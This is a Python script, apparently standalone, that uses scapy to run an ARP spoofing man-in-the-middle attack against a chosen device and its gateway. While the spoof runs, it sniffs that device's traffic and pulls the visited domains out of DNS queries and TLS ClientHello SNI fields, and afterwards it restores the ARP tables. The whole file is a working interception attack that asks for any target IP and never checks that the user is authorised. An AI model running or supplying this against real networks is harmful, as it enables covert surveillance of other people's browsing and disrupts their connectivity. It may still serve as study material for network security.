import sys
import time
import re
import threading
from scapy.all import ARP, Ether, srp, sendp, conf, sniff, IP, DNS, DNSQR, TCP, Raw

conf.verb = 0

def get_mac(ip):
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = broadcast / arp_request
    result = srp(packet, timeout=3, verbose=False)[0]
    if result:
        return result[0][1].hwsrc
    return None

def spoof(target_ip, target_mac, spoof_ip):
    ether = Ether(dst=target_mac)
    arp = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    packet = ether / arp
    sendp(packet, verbose=False)

def restore(target_ip, target_mac, source_ip, source_mac):
    ether = Ether(dst=target_mac)
    arp = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=source_ip, hwsrc=source_mac)
    packet = ether / arp
    sendp(packet, count=4, verbose=False)

def looks_like_client_hello(data):
    """Checks just the fixed header bytes that a real ClientHello always
    starts with, before attempting full parsing. Most port 443 packets
    are ongoing encrypted traffic, not handshakes, so this lets us tell
    the difference instead of miscounting every packet as a failure."""
    if len(data) < 6:
        return False
    return data[0] == 0x16 and data[1] == 0x03 and data[5] == 0x01

def extract_sni(pkt):
    try:
        data = bytes(pkt[Raw].load)

        if not looks_like_client_hello(data):
            return None, False

        pos = 5
        pos += 4  # handshake type + length
        pos += 2 + 32  # client version + random

        session_id_len = data[pos]
        pos += 1 + session_id_len

        cipher_len = int.from_bytes(data[pos:pos+2], "big")
        pos += 2 + cipher_len

        comp_len = data[pos]
        pos += 1 + comp_len

        if pos >= len(data):
            return None, True
        extensions_len = int.from_bytes(data[pos:pos+2], "big")
        pos += 2
        extensions_end = pos + extensions_len

        while pos < extensions_end and pos < len(data):
            ext_type = int.from_bytes(data[pos:pos+2], "big")
            ext_len = int.from_bytes(data[pos+2:pos+4], "big")
            ext_data_start = pos + 4

            if ext_type == 0x0000:
                list_pos = ext_data_start + 2
                name_type = data[list_pos]
                name_len = int.from_bytes(data[list_pos+1:list_pos+3], "big")
                name_start = list_pos + 3
                if name_type == 0x00:
                    hostname = data[name_start:name_start+name_len].decode("ascii", errors="ignore")
                    return hostname, True

            pos = ext_data_start + ext_len

        return None, True  # was a ClientHello, but no SNI extension found

    except (IndexError, ValueError):
        return None, True  # looked like a ClientHello but parsing broke

def run_spoof(target_ip, gateway_ip, duration_seconds=30):
    print(f"Resolving MAC addresses for {target_ip} and {gateway_ip}...")
    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)

    if not target_mac or not gateway_mac:
        print("Could not resolve one or both MAC addresses. Aborting, nothing was spoofed.")
        return

    print(f"Target: {target_ip} ({target_mac})")
    print(f"Gateway: {gateway_ip} ({gateway_mac})")
    print(f"Starting ARP spoof for {duration_seconds} seconds. Press Ctrl+C to stop early.")

    captured_packets = []
    domains_seen = []
    debug_counts = {"client_hellos_seen": 0, "sni_extracted": 0}

    def capture_handler(pkt):
        if IP not in pkt or (pkt[IP].src != target_ip and pkt[IP].dst != target_ip):
            return
        captured_packets.append(pkt)

        if DNS in pkt and pkt[DNS].qr == 0 and DNSQR in pkt:
            try:
                domain = pkt[DNSQR].qname.decode(errors="ignore").rstrip(".")
                domains_seen.append({"domain": domain, "source": "DNS query"})
            except Exception:
                pass

        elif TCP in pkt and Raw in pkt and pkt[TCP].dport == 443:
            sni, was_hello = extract_sni(pkt)
            if was_hello:
                debug_counts["client_hellos_seen"] += 1
            if sni:
                debug_counts["sni_extracted"] += 1
                domains_seen.append({"domain": sni, "source": "TLS SNI"})

    def run_sniffer():
        sniff(filter=f"host {target_ip}", prn=capture_handler, store=False, timeout=duration_seconds)

    sniffer_thread = threading.Thread(target=run_sniffer)
    sniffer_thread.start()

    try:
        start_time = time.time()
        packet_count = 0
        while time.time() - start_time < duration_seconds:
            spoof(target_ip, target_mac, gateway_ip)
            spoof(gateway_ip, gateway_mac, target_ip)
            packet_count += 2
            time.sleep(2)
        print(f"Sent {packet_count} spoof packets over {duration_seconds} seconds.")
        sniffer_thread.join()
        print(f"Captured {len(captured_packets)} packet(s) involving {target_ip}")

        unique_domains = {}
        for d in domains_seen:
            unique_domains[d["domain"]] = d["source"]

        print(f"\nDebug: {debug_counts['client_hellos_seen']} real ClientHello packet(s) seen, "
              f"{debug_counts['sni_extracted']} had an extractable SNI domain")

        print(f"\nFound {len(unique_domains)} unique domain(s):")
        for domain, source in sorted(unique_domains.items()):
            print(f"  {domain:<40} ({source})")
    except KeyboardInterrupt:
        print("\nStopped early by user.")
    finally:
        print("Restoring real ARP tables...")
        restore(target_ip, target_mac, gateway_ip, gateway_mac)
        restore(gateway_ip, gateway_mac, target_ip, target_mac)
        print("Done. Devices should have normal connectivity again.")

if __name__ == "__main__":
    target_ip = input("Target device IP (the device you want to inspect): ").strip()
    gateway_ip = input("Gateway IP (your router, e.g. 192.168.100.1): ").strip()
    duration = input("Duration in seconds (default 30): ").strip()
    duration = int(duration) if duration.isdigit() else 30

    run_spoof(target_ip, gateway_ip, duration)